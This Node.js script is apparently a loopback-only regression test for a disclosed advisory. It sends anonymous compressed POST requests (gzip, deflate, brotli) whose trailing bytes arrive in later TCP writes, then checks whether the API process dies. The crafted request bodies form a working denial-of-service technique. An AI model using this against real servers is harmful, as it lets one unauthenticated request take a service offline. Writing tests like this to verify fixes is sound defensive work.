// GHSA-27r3-jxmh-p828: compressed body whose trailing bytes arrive in LATER TCP
// writes, after the decoder already ended. One anonymous request per variant.
// Usage: node gzip-crash-chunked.mjs http://127.0.0.1:PORT [path]   exit 1 = API died
import zlib from 'node:zlib';
import net from 'node:net';

const base = new URL(process.argv[2]);
if (base.hostname !== '127.0.0.1') throw new Error('loopback only');
const path = process.argv[3] ?? '/api/v1/auth/login';
const sleep = (ms) => new Promise((f) => setTimeout(f, ms));
const alive = async () => { try { return (await fetch(new URL('/health/live', base), { signal: AbortSignal.timeout(2000) })).status === 200; } catch { return false; } };

function raw(encoding, parts, gap) {
  return new Promise((resolve) => {
    const total = parts.reduce((n, p) => n + p.length, 0);
    const sock = net.connect(Number(base.port), '127.0.0.1');
    let out = '';
    sock.on('data', (d) => (out += d));
    sock.on('error', () => {});
    sock.on('connect', async () => {
      sock.write(`POST ${path} HTTP/1.1\r\nHost: ${base.host}\r\nContent-Type: application/json\r\nContent-Encoding: ${encoding}\r\nContent-Length: ${total}\r\nConnection: keep-alive\r\n\r\n`);
      for (const p of parts) { if (sock.destroyed) break; sock.write(p); await sleep(gap); }
      await sleep(500);
      sock.destroy();
      resolve(out.split('\r\n')[0] || '(no response)');
    });
  });
}

const json = Buffer.from(JSON.stringify({ email: 'nobody@exemplo.local', password: 'x' }));
const frames = { gzip: zlib.gzipSync(json), deflate: zlib.deflateSync(json), br: zlib.brotliCompressSync(json) };
if (!(await alive())) { console.log('API not alive before the test'); process.exit(2); }
for (const gap of [0, 2, 10, 60, 400]) for (const [enc, frame] of Object.entries(frames)) {
  for (const [label, first] of [['NUL padding glued to frame', Buffer.concat([frame, Buffer.alloc(4)])], ['junk glued to frame', Buffer.concat([frame, Buffer.from('JUNK')])], ['frame alone', frame]]) {
    const status = await raw(enc, [first, Buffer.alloc(32 * 1024, 0x41), Buffer.alloc(128 * 1024, 0x42), Buffer.alloc(1024, 0x43)], gap);
    await sleep(300);
    const ok = await alive();
    console.log(JSON.stringify({ gap, encoding: enc, label, status, apiAliveAfter: ok }));
    if (!ok) { console.log('DEFECT PRESENT: one anonymous request killed the API process'); process.exit(1); }
  }
}
console.log('API survived');
